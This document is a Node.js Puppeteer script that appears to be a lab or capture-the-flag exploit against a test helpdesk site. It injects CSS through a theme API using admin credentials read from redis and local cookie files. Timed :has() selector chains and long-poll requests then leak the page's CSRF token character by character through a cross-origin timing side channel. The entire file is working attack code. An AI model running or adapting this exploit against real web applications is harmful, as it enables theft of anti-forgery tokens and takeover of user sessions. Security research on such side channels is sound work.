const fs = require('fs');
const http = require('http');
const puppeteer = require('/tmp/olt-tools/node_modules/puppeteer-core');
const HELPDESK = 'http://helpdesk.tessera.test';
const FILES = 'http://files.tessera.test:8081';
const password = require('child_process').execFileSync('redis-cli', ['get', 'bootstrap:admin_password'], { encoding: 'utf8' }).trim();
const sid = fs.readFileSync('/tmp/olt-local-cookies.txt', 'utf8').split('\n').find(x => x.includes('tessera_sid')).split('\t').pop();
const token = fs.readFileSync('/tmp/olt-local-settings.html', 'utf8').match(/<code class="token">([^<]+)/)[1];
const HEX = '0123456789abcdef';

function setTheme(primary, surface) {
  return new Promise((resolve, reject) => {
    const body = JSON.stringify({ primary, surface });
    const req = http.request(HELPDESK + '/api/v1/theme', { method: 'PUT', headers: { Authorization: `Bearer ${token}`, 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(body) } }, res => { res.resume(); res.on('end', resolve); });
    req.on('error', reject); req.end(body);
  });
}
const BASE = 400, STEP = 150;
const T = i => BASE + STEP * i;
const holdCSS = `red;background-image:${Array.from({ length: 5 }, (_, i) => `url(/api/live/poll?timeout=6000&a=${i})`).join(',')};`;
function chainCSS(prefix) {
  let css = 'red;background-image:var(--x,none);';
  for (let i = 0; i < 15; i++) css += `&:not(:has(input[value^="${prefix}${HEX[i]}"])){--x:url(/api/live/poll?timeout=${T(i)}&d=${i});`;
  return css;
}
const CAL_TIMEOUT = 1500;
const calCSS = `red;background-image:var(--x,none);&:has(input[name="_csrf"]){--x:url(/api/live/poll?timeout=${CAL_TIMEOUT}&cal=1);`;
(async () => {
  const browser = await puppeteer.launch({ executablePath: process.env.OLT_CHROME || '/usr/local/bin/google-chrome', headless: 'new', args: ['--no-sandbox', '--disable-dev-shm-usage'] });
  const admin = await browser.newPage();
  await admin.goto(HELPDESK + '/login');
  await admin.type('input[name=username]', 'admin'); await admin.type('input[name=password]', password);
  await Promise.all([admin.waitForNavigation(), admin.click('button[type=submit]')]);
  const real = await admin.$eval('meta[name=csrf-token]', e => e.content);
  await admin.setCookie({ name: 'tessera_sid', value: sid, domain: '.tessera.test', path: '/theme.css', url: FILES + '/' });
  const attacker = await browser.newPage(); await attacker.goto(FILES + '/');

  async function measure(css) {
    await setTheme(css, holdCSS);
    const r = await attacker.evaluate(async ({ helpdesk, waitMs }) => {
      const w = window.open(helpdesk + '/settings', 'p');
      await new Promise(r => setTimeout(r, waitMs));
      const t0 = performance.now();
      let finished = -1;
      const p = fetch(`${helpdesk}/api/live/poll?timeout=0&t=${Date.now()}`, { mode: 'no-cors', credentials: 'include' })
        .catch(() => {}).then(() => { finished = performance.now() - t0; });
      await Promise.race([p, new Promise(r => setTimeout(r, 4000))]);
      if (w) w.close();
      return Math.round(finished < 0 ? 4000 : finished);
    }, { helpdesk: HELPDESK, waitMs: 350 });
    return r;
  }
  console.log('real token:', real, 'css length (worst):', chainCSS('0'.repeat(31)).length);
  const calLatency = await measure(calCSS);
  const D = CAL_TIMEOUT - calLatency;
  console.log('calibration latency', calLatency, '-> D', D);
  let prefix = '';
  const started = Date.now();
  for (let i = 0; i < 12; i++) {
    const ms = await measure(chainCSS(prefix));
    const est = ms + D;
    let d = est < BASE - STEP / 2 ? 0 : Math.round((est - BASE) / STEP) + 1;
    d = Math.max(0, Math.min(15, d));
    const guess = HEX[d];
    console.log(`pos ${i}: latency ${ms} est ${est} -> ${guess} (expected ${real[i]}) ${guess === real[i] ? 'OK' : 'MISS'} total ${((Date.now() - started) / 1000).toFixed(1)}s`);
    prefix += guess;
  }
  console.log('leaked:', prefix, 'real:', real.slice(0, 12));
  await browser.close();
})();
